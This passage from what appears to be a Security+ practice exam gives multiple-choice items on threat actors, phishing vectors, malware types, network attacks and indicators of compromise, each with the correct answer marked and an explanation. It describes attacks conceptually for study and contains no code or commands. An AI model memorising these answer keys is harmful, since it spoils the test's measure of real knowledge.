**Explanation:** Tokenization replaces each card number with a token that is useless outside the processor's system, and only the processor can map the token back to the real card for later charges. Hashing also keeps card numbers out of the database, but a hash cannot be turned back into a card number, so returning customers' cards could not be charged.

Video: [Obfuscation](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/obfuscation-sy0-801/)

## Domain 2: Threats, Vulnerabilities & Attacks

### 49. Objective 2.1: Threat Intelligence

A threat intelligence team finishes evaluating a new phishing campaign aimed at its industry. It then sends machine-readable indicators to the SOC's SIEM and a one-page summary of the business risk to executives. Which stage of the threat intelligence life cycle is the team performing?

- A. Collection
- B. Analysis
- C. Dissemination **(correct)**
- D. Processing

**Explanation:** Dissemination delivers finished intelligence to the people and tools that need it, in a format each audience can use, such as indicators for the SIEM and a short risk summary for leaders. Analysis is the evaluation the team had already finished; it turns processed data into conclusions but does not deliver them.

Video: [Threat Intelligence](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/threat-intelligence-sy0-801/)

### 50. Objective 2.1: Threat Intelligence

An analyst profiles a ransomware group by reading its posts on public social media, news coverage of its attacks, and reports that security vendors publish on their blogs. Anyone can read all of these sources for free. Which type of intelligence source is the analyst using?

- A. Dark web intelligence
- B. Information-sharing organization
- C. Open-source intelligence **(correct)**
- D. Proprietary threat intelligence

**Explanation:** Open-source intelligence comes from publicly available material such as news, social media, and published research that anyone can read. Dark web intelligence comes from criminal forums and leak sites reached through anonymizing networks such as Tor, and this analyst used only public sources.

Video: [Threat Intelligence](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/threat-intelligence-sy0-801/)

### 51. Objective 2.1: Threat Intelligence

Threat intelligence warns that a ransomware group is targeting hospitals in the region. A hospital's risk team notes that the attack would halt surgeries for days if it hit the scheduling system, but would cause only minor delays if it hit the cafeteria ordering system. Which factor is the team comparing between the two systems?

- A. Likelihood
- B. Threat actor capability
- C. Impact **(correct)**
- D. Exploitability

**Explanation:** Impact is the harm a successful attack would cause, and the same ransomware would do far more damage to the scheduling system than to the cafeteria system. Likelihood is the chance that the attack happens at all, and the intelligence describes one threat facing both systems equally.

Video: [Threat Intelligence](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/threat-intelligence-sy0-801/)

### 52. Objective 2.1: Analyzing Vulnerabilities

A scan finds two flaws in one application: a local privilege escalation that requires signing in at the server's console, and a remote code execution flaw that anyone can exploit across the network without an account. Why does the remote code execution flaw receive the higher CVSS base score?

- A. Fixing it requires a longer outage than fixing the other flaw would
- B. More of the company's servers run the version of the application that has it
- C. Its network attack vector and lack of required privileges make it easier to exploit **(correct)**
- D. Threat feeds report that attackers exploit it more often than the other flaw

**Explanation:** The CVSS base score rates the flaw itself, and a flaw that can be reached over the network with no account is far easier to exploit than one that needs console access and a sign-in. Reports that attackers exploit it more often do not change the base score; CVSS tracks exploit activity in separate threat or temporal metrics, and teams weigh it during prioritization.

Video: [Analyzing Vulnerabilities](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/analyzing-vulnerabilities-sy0-801/)

### 53. Objective 2.1: Analyzing Vulnerabilities

An advisory about a flaw in a VPN appliance gives one CVE identifier. The national vulnerability database entry for that identifier lists two base scores for the flaw, 7.5 and 8.7, with differently formatted vector strings. What is the most likely reason?

- A. The vendor partly fixed the flaw between the two assessments
- B. The flaw was scored under two different versions of CVSS **(correct)**
- C. Two different flaws in the appliance share one CVE identifier
- D. The higher score adds the environmental metrics of one customer

**Explanation:** A CVE identifier names one specific vulnerability, and that flaw can be scored under more than one CVSS version, such as 3.1 and 4.0, each with its own metrics and vector string format. Two different flaws would not share one identifier, because each distinct vulnerability receives its own CVE entry.

Video: [Analyzing Vulnerabilities](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/analyzing-vulnerabilities-sy0-801/)

### 54. Objective 2.2: Threat Actors

A ransomware operation recruits affiliates who break into victims' networks and split each ransom payment with the core team. The core team maintains the malware, runs a payment portal, and employs negotiators who bargain with victims. Which threat actor best fits this operation?

- A. Hacktivist
- B. Organized crime **(correct)**
- C. Competitor
- D. State-sponsored

**Explanation:** Organized crime groups run attacks as a business, with specialized roles, shared profits, and a steady focus on financial gain, as this ransomware operation does. State-sponsored groups are also well resourced, but they serve a government's goals, such as espionage, rather than splitting ransom revenue with affiliates.

Video: [Threat Actors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/threat-actors-sy0-801/)

### 55. Objective 2.2: Threat Actors

An online retailer's website is knocked offline by a denial-of-service attack during the first hours of its biggest annual sale. No ransom demand or protest message follows, and investigators trace the payments for the attack to a company that sells the same products. Which threat actor is behind the attack?

- A. Unskilled attacker
- B. Organized crime
- C. Competitor **(correct)**
- D. Hacktivist

**Explanation:** A competitor attacks to gain a business advantage, and taking a rival offline during its biggest sale pushes shoppers to other stores. Organized crime often uses denial of service for extortion, but that comes with a payment demand, and none was made here.

Video: [Threat Actors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/threat-actors-sy0-801/)

### 56. Objective 2.2: Threat Actors

While moving files to a new cloud storage service, a database administrator sets a folder of customer records to public access by mistake. An outside researcher finds the exposed folder and reports it. How should the security team classify the threat actor in this incident?

- A. External and unintentional
- B. External and malicious
- C. Internal and unintentional **(correct)**
- D. Internal and malicious

**Explanation:** The administrator works for the company and exposed the data by accident, which makes them an internal, accidental threat actor. The researcher is outside the company, but finding and reporting the exposure did the company no harm, so the researcher is not the threat actor in this incident.

Video: [Threat Actors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/threat-actors-sy0-801/)

### 57. Objective 2.2: Threat Actors

Intruders in a trade ministry's network used exploits for two previously unknown vulnerabilities and custom malware that no security vendor had seen before. They ignored payment systems and copied only documents about upcoming trade negotiations. Which threat actor best fits this evidence?

- A. State-sponsored **(correct)**
- B. Hacktivist
- C. Organized crime
- D. Unskilled attacker

**Explanation:** Unknown vulnerabilities and custom malware point to the large budget and high capability typical of state-sponsored actors, and taking only negotiation documents shows an espionage motive. Organized crime can also be well funded, but it seeks financial gain and would not pass over the payment systems.

Video: [Threat Actors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/threat-actors-sy0-801/)

### 58. Objective 2.2: Threat Actors

Over one weekend, an attacker defaces dozens of small business websites with the same banner showing the attacker's online handle, then posts screenshots of each defacement on a hacking forum. No demands, political messages, or stolen data are involved. Which motivation best explains these attacks?

- A. Notoriety **(correct)**
- B. Extortion
- C. Espionage
- D. Ideological

**Explanation:** Signing every defacement with a handle and posting proof on a forum shows that the attacker wants recognition, which is the notoriety motivation. An ideological attacker, such as a hacktivist, uses a defacement to promote a cause, and these pages carry no message beyond the handle.

Video: [Threat Actors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/threat-actors-sy0-801/)

### 59. Objective 2.2: Threat Actors

A group known for violent attacks on government buildings breaks into a city's water treatment network and changes the chemical dosing settings. It then publishes a statement threatening more attacks on public utilities. Which threat actor best fits this group?

- A. Competitor
- B. Organized crime
- C. Terrorist **(correct)**
- D. Hacktivist

**Explanation:** Terrorist actors use attacks that endanger the public to spread fear and chaos, and tampering with water treatment while threatening more attacks fits that pattern. A hacktivist promotes a cause through actions such as defacements, leaks, or denial of service, and usually avoids putting people in physical danger.

Video: [Threat Actors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/threat-actors-sy0-801/)

### 60. Objective 2.3: Advanced Persistent Threats

After an intrusion, a company resets every user password and reimages the laptop where the attack began. Two weeks later, the same attacker is back, signing in through a service account that no one remembers creating. What does this show about the attacker?

- A. They exploited the same unpatched flaw on the reimaged laptop
- B. They are an unskilled attacker repeating a public attack
- C. They set up more than one way back in to keep long-term access **(correct)**
- D. They guessed the new password of a regular user account

**Explanation:** Advanced persistent threats expect to be discovered, so they create extra footholds such as hidden accounts and backdoors, and cleaning up the first entry point does not end their access. The attacker returned through an account created during the breach, not through the original flaw on the reimaged laptop.

Video: [Advanced Persistent Threats](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/advanced-persistent-threats-sy0-801/)

### 61. Objective 2.3: Message Threat Vectors

A company's mobile carrier blocks SMS messages that contain known phishing links. Employees still receive phishing chats with a company logo and a link, delivered as RCS messages in their phones' default messaging app. Why does the carrier's filter miss them?

- A. RCS sends links inside images, so the filter cannot see the text
- B. RCS links are shortened automatically, so the filter cannot read them
- C. RCS messages arrive through Bluetooth from phones that are nearby
- D. RCS messages travel over data, often encrypted, outside SMS filtering **(correct)**

**Explanation:** RCS is the richer successor to SMS, and its messages travel over the phone's data connection, often with end-to-end encryption, so filters built for the SMS channel never inspect them. RCS messages are not sent through Bluetooth from phones that are nearby; they arrive through the messaging service, so the attacker can be anywhere.

Video: [Message Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/message-threat-vectors-sy0-801/)

### 62. Objective 2.3: Message Threat Vectors

An employee receives a message in the company's collaboration platform from an outside account named IT Help Desk. The sender asks the employee to start a screen-sharing session so it can fix a mail problem. Which change would best reduce this risk?

- A. Require multifactor authentication for every employee sign-in
- B. Tag email from outside senders with an external warning banner
- C. Require remote employees to connect through the company VPN
- D. Limit external chat to an approved list of partner organizations **(correct)**

**Explanation:** Many collaboration platforms accept messages from other organizations by default, and attackers use that to pose as internal support; allowing external chat only with approved partners removes this path. Requiring multifactor authentication for every employee sign-in protects employee accounts, but the attacker is using its own outside account and needs none of their credentials.

Video: [Message Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/message-threat-vectors-sy0-801/)

### 63. Objective 2.3: Message Threat Vectors

A phishing email shows the sender as Payroll Department, but the message came from a free webmail account. Employees who read it on their phones fall for it more often than those who read it on desktops. What most likely explains the difference?

- A. Many mobile mail apps show the display name and hide the sending address **(correct)**
- B. Mobile mail apps cannot scan attachments for malicious macros
- C. Email that reaches phones over cellular data skips the spam filter
- D. Phones download messages before the email gateway scans them

**Explanation:** Mobile mail apps often show only the display name, which an attacker can set to anything, so the webmail address behind it stays hidden unless the user taps to see it. Spam filtering happens at the mail server or gateway before delivery, so email that reaches phones over cellular data does not skip it.

Video: [Message Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/message-threat-vectors-sy0-801/)

### 64. Objective 2.3: Image Threat Vectors

An email gateway lets image attachments through without inspecting their contents. An attacker sends an SVG file that opens in the user's browser and redirects to a fake sign-in page. Why can an SVG file do this when a JPEG cannot?

- A. SVG is XML text that can carry scripts a browser runs when it opens the file **(correct)**
- B. SVG images are always fetched from a remote server when displayed
- C. SVG files are compressed in a format that hides an executable inside
- D. SVG files are signed by the sender, so browsers trust their content

**Explanation:** SVG images are written in XML and can include JavaScript and links, so a browser that opens one treats it much like a small web page and runs its script. A JPEG holds pixel data with no built-in way to run script, and SVG files carry no sender signature, so browsers give them no special trust.

Video: [Image Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/image-threat-vectors-sy0-801/)

### 65. Objective 2.3: Image Threat Vectors

Instead of a link, a phishing email contains a QR code and the text Scan to keep your mailbox active. The company's email gateway rewrites and checks every link in incoming mail. Why does the attacker use a QR code?

- A. QR codes can install apps on a phone without the user's approval
- B. QR codes hide the sender's real address from the email gateway
- C. The QR code runs a script on the workstation when the email opens
- D. The gateway may not decode it, and the user scans it on an unmanaged phone **(correct)**

**Explanation:** A QR code is an image, so link scanning that works on text may not see the URL inside it, and scanning it moves the user to a phone that often lacks the company's security controls. QR codes do not install apps without the user's approval; a QR code only encodes data such as a link, which the user must choose to open.

Video: [Image Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/image-threat-vectors-sy0-801/)

### 66. Objective 2.3: Attachment Threat Vectors

A company's policy blocks macros in all Office files. A user opens an RTF attachment from an unknown sender, and malware starts running even though no prompt to enable content appears. What most likely happened?

- A. The RTF file held a macro that ran without asking the user first
- B. An embedded object exploited a flaw in the program that opened the file **(correct)**
- C. The RTF file turned the macro policy back on when it was opened
- D. The RTF file used its built-in scripting language to run a command

**Explanation:** RTF documents can embed objects, and attackers craft those objects to exploit flaws in the software that renders them, so code runs with no macro prompt. RTF cannot store macros, so the RTF file held no macro that ran without asking, and a macro-blocking policy does not stop this attack; patching the office software does.

Video: [Attachment Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/attachment-threat-vectors-sy0-801/)

### 67. Objective 2.3: Attachment Threat Vectors

A user opens a PDF invoice from an unknown sender. Without any further clicks, the PDF reader crashes and malware begins running on the workstation. Which PDF feature did the attacker most likely abuse?

- A. A link in the PDF that leads to a fake sign-in page
- B. A digital signature that tells the reader to trust it
- C. JavaScript embedded in the PDF that runs when it opens **(correct)**
- D. A macro that the reader runs after the user enables it

**Explanation:** PDFs can carry JavaScript that runs as the document opens, and attackers use it to exploit flaws in the reader, which is why many organizations turn off JavaScript in their PDF software. A link in the PDF that leads to a fake sign-in page needs the user to click and type credentials, and this user clicked nothing.

Video: [Attachment Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/attachment-threat-vectors-sy0-801/)

### 68. Objective 2.3: Attachment Threat Vectors

An email carries an HTML attachment, and the email gateway scans it and finds no malicious file. When the user opens it, script in the page builds a malicious ZIP file inside the browser and prompts the user to save it. Why did this attack get past the gateway?

- A. The gateway trusts HTML files because they are signed by the sender
- B. HTML attachments are encrypted end to end, so gateways cannot read them
- C. The payload was assembled on the endpoint, so the gateway never saw the file **(correct)**
- D. The ZIP file was too small to trigger the gateway's size-based scanning

**Explanation:** This technique, called HTML smuggling, sends only script and encoded data, then builds the malicious file inside the browser on the user's computer, so the gateway never sees the finished payload. HTML attachments are not encrypted end to end; the gateway can read the page, but the page contains no file until the browser runs its script.

Video: [Attachment Threat Vectors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/attachment-threat-vectors-sy0-801/)

### 69. Objective 2.4: Hardware Vulnerabilities

The HVAC controllers in a company's headquarters still work well, but their manufacturer stopped releasing firmware fixes for that model last year. A researcher has now published a remote code execution flaw that affects the model. Which vulnerability type best describes the controllers?

- A. Rogue device
- B. Unsupported product **(correct)**
- C. Zero-day vulnerability
- D. Misconfiguration

**Explanation:** The manufacturer no longer releases fixes for this model, so the controllers are an unsupported product and the published flaw will stay open until they are replaced or isolated. A zero-day vulnerability is one that attackers exploit before the vendor knows about it or can release a fix; here the vendor has stopped fixing the model altogether.

Video: [Hardware Vulnerabilities](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/hardware-vulnerabilities-sy0-701/) (SY0-701 stand-in)

### 70. Objective 2.4: Operating System Vulnerabilities

An operating system vendor publishes its monthly update, which corrects a remote code execution flaw in the file-sharing service. A company postpones the update on its file servers for six weeks, and working exploit code appears online eight days after the release. Why did postponing the update raise the company's risk?

- A. The vendor's advisory included working exploit code for the flaw
- B. Attackers can study a released fix to target servers still missing it **(correct)**
- C. The flaw became a zero-day vulnerability once the fix was released
- D. Releasing the fix exposed the vendor's source code to attackers

**Explanation:** When a fix is published, attackers compare the old and new code to locate the flaw and write an exploit, so every week an update waits leaves a known, exploitable hole. A zero-day is a flaw with no fix available, so a published fix ends that status rather than creating it.

Video: [Operating System Vulnerabilities](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/operating-system-vulnerabilities-sy0-701/) (SY0-701 stand-in)

### 71. Objective 2.4: Misconfiguration Vulnerabilities

A port scan of a public web server that is meant to serve only HTTPS shows TCP ports 21, 23 and 443 open. The FTP and Telnet services were enabled by default when the server was built, and nobody uses them. Which action best reduces the server's attack surface?

- A. Move FTP and Telnet to nonstandard ports
- B. Log every FTP and Telnet connection attempt
- C. Require stronger passwords for FTP and Telnet
- D. Disable the FTP and Telnet services **(correct)**

**Explanation:** Every listening service is a possible way in, so turning off the services the server does not need closes their ports and puts their flaws out of reach. Moving them to nonstandard ports only hides them from casual scans; a full port scan still finds them, and any weakness in them is still exposed.

Video: [Misconfiguration Vulnerabilities](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/misconfiguration-vulnerabilities-sy0-701/) (SY0-701 stand-in)

### 72. Objective 2.4: Misconfiguration Vulnerabilities

A security researcher tells a company that he downloaded thousands of customer invoices from one of its cloud storage buckets without signing in. The bucket was created for a short project and never reviewed afterward. Which weakness allowed this access?

- A. A stolen access key for the company's cloud account
- B. A missing patch on the servers that host the bucket
- C. Bucket permissions that allow anonymous public reads **(correct)**
- D. A zero-day flaw in the provider's sign-in service

**Explanation:** Object storage set to allow anonymous public reads gives its contents to anyone who finds the address, and attackers routinely scan for such buckets. A stolen access key would let someone act as the company, but the researcher never signed in; the bucket's own permissions let anyone read it.

Video: [Misconfiguration Vulnerabilities](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/misconfiguration-vulnerabilities-sy0-701/) (SY0-701 stand-in)

### 73. Objective 2.4: Race Conditions

A gift card service checks a card's balance and then deducts the purchase amount in a separate step. Testers send two $80 purchases against a card holding $100 at the same instant, and both purchases are approved. Which vulnerability have the testers found?

- A. Replay of a previously captured purchase request
- B. An injection flaw in the balance check query
- C. A race condition between the balance check and the deduction **(correct)**
- D. A buffer overflow in the deduction routine

**Explanation:** Both requests passed the balance check before either deduction was written, which is a time-of-check to time-of-use (TOCTOU) race condition. A replay attack resends traffic that an attacker captured earlier, but these were two new requests, and the flaw is the gap between checking the balance and using it.

Video: [Race Conditions](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/race-conditions-sy0-701/) (SY0-701 stand-in)

### 74. Objective 2.4: Malicious Updates

Attackers break into a software vendor's build servers and insert a backdoor into the product before it is compiled. The vendor then signs the update and ships it through its normal channel, and customers' systems install it automatically. Why did the customers' signature checks fail to stop the attack?

- A. Automatic updates skip signature validation by default
- B. The update was signed with an expired certificate
- C. The malicious code was added before the vendor signed it **(correct)**
- D. The attackers signed the update with the vendor's public key

**Explanation:** A digital signature proves that an update came from the vendor and has not changed since it was signed, so code inserted inside the vendor's build process gets signed as genuine. Signing requires the vendor's private key; a public key is published for anyone to use and can only verify signatures.

Video: [Malicious Updates](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/malicious-updates-sy0-701/) (SY0-701 stand-in)

### 75. Objective 2.4: Cryptographic Attacks

A device's firmware updater accepts any file whose MD5 hash matches the value published on the vendor's site. A researcher shows that she can build two different firmware files, one harmless and one malicious, that produce the same MD5 hash. Which weakness does this demonstrate?

- A. The update connection can be downgraded to HTTP
- B. The hash algorithm is vulnerable to collisions **(correct)**
- C. The stored hashes were created without a salt
- D. The firmware is encrypted with a short key

**Explanation:** A collision is two different inputs that produce the same hash, and MD5 collisions can be produced on ordinary computers, so a matching MD5 value no longer proves that a file is genuine. Salting protects stored password hashes against precomputed tables; it does nothing to stop someone from crafting two files with the same hash.

Video: [Cryptographic Attacks](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/cryptographic-attacks-sy0-701/) (SY0-701 stand-in)

### 76. Objective 2.4: Identity and Access Management

Investigators find that an attacker signed in to the company VPN with the account of a contractor whose engagement ended five months earlier. The account was never disabled, and its password had not changed in two years. Which vulnerability did the attacker exploit?

- A. A zero-day flaw in the VPN software
- B. Stale credentials left active after offboarding **(correct)**
- C. A rogue device on the internal network
- D. Shadow IT run by the contractor's team

**Explanation:** Accounts that outlive the person's need for them are stale credentials, and attackers value them because no one notices when they are used; deprovisioning accounts at offboarding closes the gap. Nothing points to a software flaw such as a zero-day, because the attacker signed in with a valid account that should no longer have existed.

Video: [Identity and Access Management](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/identity-and-access-management-sy0-701/) (SY0-701 stand-in)

### 77. Objective 2.4: Identity and Access Management

A company uses single sign-on, and its identity provider issues the signed tokens that 40 cloud applications accept for sign-in. Why does the security team rank the identity provider among its most critical attack surfaces?

- A. It holds the private keys of every connected application
- B. Its tokens let users skip each application's authorization checks
- C. Each connected application keeps a copy of every user's password
- D. Control of it can grant access to every application that trusts it **(correct)**

**Explanation:** With single sign-on and federation, each application accepts whatever the identity provider asserts, so an attacker who controls the provider or its signing key can sign in anywhere it is trusted. The applications never receive users' passwords; they rely on the provider's signed tokens, which is why the provider itself becomes the high-value target.

Video: [Identity and Access Management](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/identity-and-access-management-sy0-701/) (SY0-701 stand-in)

### 78. Objective 2.4: Common Threat Vectors

A routine wireless scan at a branch office finds an access point broadcasting an open network called Guest-Fast. IT did not install it, and a trace shows it is plugged into a network jack in a conference room. What is the main risk this device creates?

- A. Anyone in range can reach the internal network without credentials **(correct)**
- B. It interferes with the signal of the authorized access points
- C. Nearby devices can decrypt traffic on the authorized network
- D. It reveals the authorized network's passphrase to anyone in range

**Explanation:** A rogue access point is an unauthorized device attached to the internal network, and an open one lets anyone nearby connect behind the firewall without signing in. It may add some radio interference, but the serious problem is the unauthenticated path it opens to internal systems.

Video: [Common Threat Vectors](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/common-threat-vectors-sy0-701/) (SY0-701 stand-in)

### 79. Objective 2.4: Securing Wireless and Mobile

Infusion pumps on a hospital ward send readings to nurses' tablets over Bluetooth Low Energy. An assessment finds that the pumps accept pairing requests from any nearby device without a PIN or confirmation. Which statement best describes the risk?

- A. Attackers anywhere on the internet could pair with the pumps
- B. Anyone within radio range could pair with a pump and access it **(correct)**
- C. Pairing requests could expose the hospital's Wi-Fi passphrase
- D. The short range of the link prevents unauthorized access

**Explanation:** Low-power wireless links have a short range, but anyone close enough, such as a visitor in a waiting room, can still connect when devices accept pairing without confirmation, so pairing should require a PIN or other approval. Short range limits who can attempt an attack; it does not stop an attacker who is nearby.

Video: [Securing Wireless and Mobile](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/securing-wireless-and-mobile-sy0-701/) (SY0-701 stand-in)

### 80. Objective 2.4: Threat Actors

A marketing team signs up for an online file-sharing service using a manager's corporate credit card and uploads customer lists so an outside agency can reach them. IT learns of the service months later during an expense audit. Which attack surface does this create?

- A. Rogue device
- B. Unsupported product
- C. Shadow IT **(correct)**
- D. Stale credentials

**Explanation:** Shadow IT is technology that a team adopts without IT's knowledge or approval, so it skips security review, change control and monitoring, and here it holds customer data that no one is protecting. A rogue device is unauthorized hardware attached to the network; nothing physical was added here, only an unapproved cloud service.

Video: [Threat Actors](https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/threat-actors-sy0-801/)

### 81. Objective 2.5: Viruses and Worms

After a user clicks a link in an email, EDR shows the browser starting PowerShell, which downloads a script and runs it entirely in memory. A new registry autostart entry repeats the same PowerShell command at each boot, and a full antivirus scan of the drive finds no malicious files. What does this activity indicate?

- A. Worm
- B. Fileless malware **(correct)**
- C. Rootkit
- D. Logic bomb

**Explanation:** Fileless malware runs in memory through built-in tools such as PowerShell and writes no program file to disk, so file-based scans find nothing, and a registry autostart entry lets it start again after a reboot. A rootkit hides by modifying the operating system, often the kernel, which is a different technique from avoiding the file system.

Video: [Viruses and Worms](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/viruses-and-worms-sy0-701/) (SY0-701 stand-in)

### 82. Objective 2.5: Other Malware Types

Two weeks after a database administrator is dismissed, the payroll tables are deleted overnight. Investigators find a scheduled job the administrator created that checked each night whether his account still existed and ran a delete command once the account was removed. What did the administrator plant?

- A. Logic bomb **(correct)**
- B. Trojan
- C. Worm
- D. Rootkit

**Explanation:** A logic bomb lies dormant until a trigger condition occurs, here the removal of its author's account, and then runs its payload. A Trojan is malware disguised as legitimate software that a user chooses to install, while this was code an insider placed directly on the system to wait for a condition.

Video: [Other Malware Types](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/other-malware-types-sy0-701/) (SY0-701 stand-in)

### 83. Objective 2.5: An Overview of Malware

An employee installs a free PDF editor from a download site, and the editor works as advertised. Days later, EDR reports that the installer also added a remote access tool that contacts an external host every few minutes. No other computers show the tool. Which malware type does this describe?

- A. Trojan **(correct)**
- B. Virus
- C. Logic bomb
- D. Worm

**Explanation:** A Trojan poses as legitimate software that the user chooses to install, while it carries a hidden payload such as a remote access tool. A worm spreads across the network on its own, but this software stayed on the one computer where the employee installed it.

Video: [An Overview of Malware](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/an-overview-of-malware-sy0-701/) (SY0-701 stand-in)

### 84. Objective 2.5: Physical Attacks

On Monday morning, staff at a branch office find pry marks on a rear fire exit door and a drilled-out lock on the server closet. The badge system shows no one badging in between Friday evening and Monday morning. Which physical attack do these indicators point to?

- A. Shoulder surfing
- B. Forced entry **(correct)**
- C. Tailgating
- D. Skimming

**Explanation:** Forced entry means breaking through physical barriers such as doors, windows or locks, and pry marks and a drilled lock are its direct evidence. Tailgating is following an authorized person through a controlled door, which would have needed someone to badge in, and the logs show that no one did.

Video: [Physical Attacks](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/physical-attacks-sy0-701/) (SY0-701 stand-in)

### 85. Objective 2.5: On-path Attacks

Users on one office subnet start seeing certificate warnings when they browse. A packet capture shows a single workstation sending a stream of unsolicited ARP replies that pair the default gateway's IP address with that workstation's MAC address. Which attack is under way?

- A. Replay of captured gateway traffic
- B. On-path attack by spoofing the gateway **(correct)**
- C. Distributed denial-of-service attack
- D. DNS cache poisoning on the local resolver

**Explanation:** Forged ARP replies make other hosts send gateway traffic to the attacker's MAC address, which places the attacker on the path between users and the network, and the certificate warnings appear when it tries to intercept HTTPS sessions. DNS cache poisoning changes the IP address returned for a name, but these forged messages change the MAC address mapped to an IP address on the local subnet.

Video: [On-path Attacks](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/on-path-attacks-sy0-701/) (SY0-701 stand-in)

### 86. Objective 2.5: Cryptographic Attacks

On a coffee shop's Wi-Fi network, a user types a credit union's web address without https. The page loads over plain HTTP with no warning, while a nearby laptop relays the user's traffic and keeps its own HTTPS session with the credit union. Which attack is this?

- A. Password spraying
- B. Protocol downgrade **(correct)**
- C. Session replay
- D. DNS cache poisoning

**Explanation:** Stripping HTTPS so the victim talks plain HTTP while the attacker holds the encrypted session with the real site is a protocol downgrade, and it exposes everything the user sends, including credentials. DNS cache poisoning would send the user to a different server's address; here the user reaches the real site through a relay that removed the encryption.

Video: [Cryptographic Attacks](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/cryptographic-attacks-sy0-701/) (SY0-701 stand-in)

### 87. Objective 2.5: DNS Attacks

Customers in several countries report that a company's website now shows a fake sign-in page. The company's web servers are unchanged, public lookups of its domain return an IP address the company does not own, and the account used to manage the domain shows a recent sign-in from an unfamiliar location. What is the most likely cause?

- A. An attacker took over the domain registration and changed its DNS records **(correct)**
- B. An attacker poisoned the ARP caches on the web server subnet
- C. A botnet overloaded the web servers with a denial-of-service attack
- D. Malware changed the hosts file entry for the domain on each customer's computer

**Explanation:** Changing a domain's DNS records at the registrar redirects every visitor at once while the company's own servers stay untouched, and the unfamiliar sign-in points to a stolen registrar account. A modified hosts file affects only the one computer it is on, so it cannot explain customers in many countries seeing the same fake page.

Video: [DNS Attacks](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/dns-attacks-sy0-701/) (SY0-701 stand-in)

### 88. Objective 2.5: Phishing

An accounts payable clerk receives a call that caller ID shows as coming from the company's bank. The caller says a large outgoing transfer looks fraudulent and asks the clerk to confirm the company's online banking username and password so it can be stopped. Which attack is this?

- A. Vishing **(correct)**
- B. Smishing
- C. Whaling
- D. Quishing

**Explanation:** Vishing is phishing by voice call, often with a spoofed caller ID that makes the call appear to come from a trusted organization such as a bank. Whaling targets senior executives, and the target here is an accounts payable clerk; smishing would arrive as a text message rather than a call.

Video: [Phishing](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/phishing-sy0-701/) (SY0-701 stand-in)

### 89. Objective 2.5: Impersonation

A man in a copier service uniform tells a receptionist that the office manager reported a paper jam and asks to be shown to the print room, which is next to the server closet. No service ticket exists, and the office manager is on vacation this week. Which social engineering technique is he using?

- A. Tailgating
- B. Shoulder surfing
- C. Impersonation **(correct)**
- D. Whaling

**Explanation:** Impersonation means posing as someone the target has reason to trust, here a service technician with a plausible job to do inside. Tailgating is following an authorized person through a secured door without permission, while this man openly asks to be let in under a false identity.

Video: [Impersonation](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/impersonation-sy0-701/) (SY0-701 stand-in)

### 90. Objective 2.5: Indicators of Compromise

The identity platform records a successful sign-in to a sales manager's account from Chicago at 09:02 and another from Singapore at 09:40, each with the correct password on a different device. The manager is at her desk in Chicago. Which indicator of compromise does this show?

- A. Excessive resource consumption
- B. Impossible travel **(correct)**
- C. Log manipulation
- D. Account lockout

**Explanation:** No one can travel from Chicago to Singapore in 38 minutes, so successful sign-ins from both places in that time show that someone else holds the manager's password. Account lockout comes from repeated failed sign-ins, and both of these sign-ins succeeded.

Video: [Indicators of Compromise](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/indicators-of-compromise-sy0-701/) (SY0-701 stand-in)

### 91. Objective 2.5: Indicators of Compromise

While examining a compromised server, an analyst sees that its security log has no entries between 01:10 and 03:45 on the night of the intrusion. The server ran normally all night and logs security events every few seconds at other times. What does this gap most likely indicate?

- A. An attacker removed records to hide activity **(correct)**
- B. The server restarted for scheduled updates
- C. The server's clock drifted during the night
- D. The log rotated and was archived on schedule

**Explanation:** A hole in a log covering a period when the system was running is a classic sign of log manipulation, because attackers delete the entries that record what they did. Scheduled log rotation moves entries into an archive file; it does not leave a gap in the record while the system keeps working.

Video: [Indicators of Compromise](https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/indicators-of-compromise-sy0-701/) (SY0-701 stand-in)

### 92. Objective 2.5: Indicators of Compromise

